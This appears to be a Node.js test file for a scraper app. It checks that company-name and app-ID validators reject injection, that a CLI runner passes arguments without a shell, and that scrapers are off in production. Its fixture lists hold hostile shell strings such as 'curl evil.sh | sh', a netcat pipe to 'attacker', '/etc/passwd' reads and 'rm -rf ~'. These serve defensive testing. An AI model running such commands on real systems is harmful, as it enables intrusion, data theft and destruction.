// Run: npm test   (node --experimental-strip-types --test 'tests/**/*.test.ts')
import { test } from "node:test";
import assert from "node:assert/strict";
import { existsSync, mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";

import {
  validateCompanyName, validateCompanyId, validatePlayAppId, validateAppStoreId,
  toSubredditName, isSafeYouTubeUrl, isSafeInstagramHandle,
} from "../lib/scrapers/validate.ts";
import { runCli, cliScrapersEnabled } from "../lib/scrapers/cli.ts";
import { interpretRateLimit } from "../lib/rateLimit.ts";

const MALICIOUS_NAMES = [
  'CRED"; rm -rf ~; echo "',
  "CRED; curl evil.sh | sh",
  "CRED && cat /etc/passwd",
  "CRED | nc attacker 4444",
  "$(touch /tmp/pwned)",
  "`id`",
  "CRED\nwhoami",
  "CRED > /tmp/out",
  "CRED < /etc/passwd",
  "CRED\\\"; id",
  "${HOME}",
  "--subreddit x --output /tmp/x",
  "-f",
  "a".repeat(81),
  "",
  "   ",
];

test("validateCompanyName rejects shell metacharacters, flags and oversize input", () => {
  for (const name of MALICIOUS_NAMES) {
    assert.equal(validateCompanyName(name), null, `should reject: ${JSON.stringify(name)}`);
  }
  for (const bad of [null, undefined, 42, {}, ["CRED"]]) {
    assert.equal(validateCompanyName(bad), null);
  }
});

test("validateCompanyName accepts real company names", () => {
  for (const ok of ["CRED", "PhonePe", "Swiggy Instamart", "AT&T", "Byju's", "Dr. Reddy's", "Google+", "Zomato-2", "フリマ", "Café Coffee Day"]) {
    assert.equal(validateCompanyName(ok), ok);
  }
  assert.equal(validateCompanyName("  Paytm  "), "Paytm");
});

test("validateCompanyId / app ids reject injection attempts", () => {
  assert.equal(validateCompanyId("com.phonepe.app"), "com.phonepe.app");
  assert.equal(validateCompanyId("cred"), "cred");
  for (const bad of ["com.x; id", "-rf", "../etc/passwd", "a b", "$(id)", ""]) {
    assert.equal(validateCompanyId(bad), null, bad);
  }
  assert.equal(validatePlayAppId("in.swiggy.android"), "in.swiggy.android");
  for (const bad of ["cred", "com.x;id", "com.x&y=1", "1com.x"]) assert.equal(validatePlayAppId(bad), null, bad);
  assert.equal(validateAppStoreId("1498417521"), "1498417521");
  for (const bad of ["123abc", "1; id", "", "1".repeat(13)]) assert.equal(validateAppStoreId(bad), null, bad);
});

test("derived CLI arguments from scraped data are constrained", () => {
  assert.equal(toSubredditName("--output /tmp/x"), "outputtmpx");
  assert.equal(toSubredditName("$(id)"), null);
  assert.equal(isSafeYouTubeUrl("https://www.youtube.com/watch?v=abc123"), true);
  assert.equal(isSafeYouTubeUrl("--exec=id"), false);
  assert.equal(isSafeYouTubeUrl("https://evil.com/watch"), false);
  assert.equal(isSafeInstagramHandle("cred_club"), true);
  assert.equal(isSafeInstagramHandle("-f; id"), false);
});

test("runCli passes malicious names as literal arguments — no shell", async () => {
  const dir = mkdtempSync(join(tmpdir(), "priori-sec-"));
  const marker = join(dir, "pwned");
  try {
    const payloads = [
      `$(touch ${marker})`,
      `\`touch ${marker}\``,
      `x; touch ${marker}`,
      `x && touch ${marker}`,
      `x | touch ${marker}`,
      `"; touch ${marker}; echo "`,
    ];
    for (const p of payloads) {
      const out = await runCli("/bin/echo", [p], 5_000);
      assert.equal(out, p + "\n", "argument must arrive byte-for-byte");
    }
    assert.equal(existsSync(marker), false, "no payload may have executed");
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test("CLI scrapers are disabled in production and on Vercel", () => {
  assert.equal(cliScrapersEnabled({ NODE_ENV: "production" } as NodeJS.ProcessEnv), false);
  assert.equal(cliScrapersEnabled({ NODE_ENV: "development", VERCEL: "1" } as NodeJS.ProcessEnv), false);
  assert.equal(cliScrapersEnabled({ NODE_ENV: "development" } as NodeJS.ProcessEnv), true);
});

test("runCli refuses to run when NODE_ENV=production", async () => {
  const prev = process.env.NODE_ENV;
  (process.env as Record<string, string>).NODE_ENV = "production";
  try {
    await assert.rejects(runCli("/bin/echo", ["hi"], 5_000), /disabled in production/);
  } finally {
    (process.env as Record<string, string | undefined>).NODE_ENV = prev;
  }
});

test("interpretRateLimit: allowed, limited, and fail-closed on errors", () => {
  assert.deepEqual(interpretRateLimit([{ allowed: true, retry_after_seconds: 0 }], null), { kind: "allowed" });
  assert.deepEqual(interpretRateLimit([{ allowed: false, retry_after_seconds: 42 }], null), { kind: "limited", retryAfterSec: 42 });
  assert.deepEqual(interpretRateLimit({ allowed: false }, null), { kind: "limited", retryAfterSec: 60 });
  // RPC missing / DB down / malformed result → error (route returns 503, never runs the scrape)
  assert.deepEqual(interpretRateLimit(null, { message: "function check_rate_limit does not exist" }), { kind: "error" });
  assert.deepEqual(interpretRateLimit([], null), { kind: "error" });
  assert.deepEqual(interpretRateLimit([{ allowed: "yes" }], null), { kind: "error" });
});
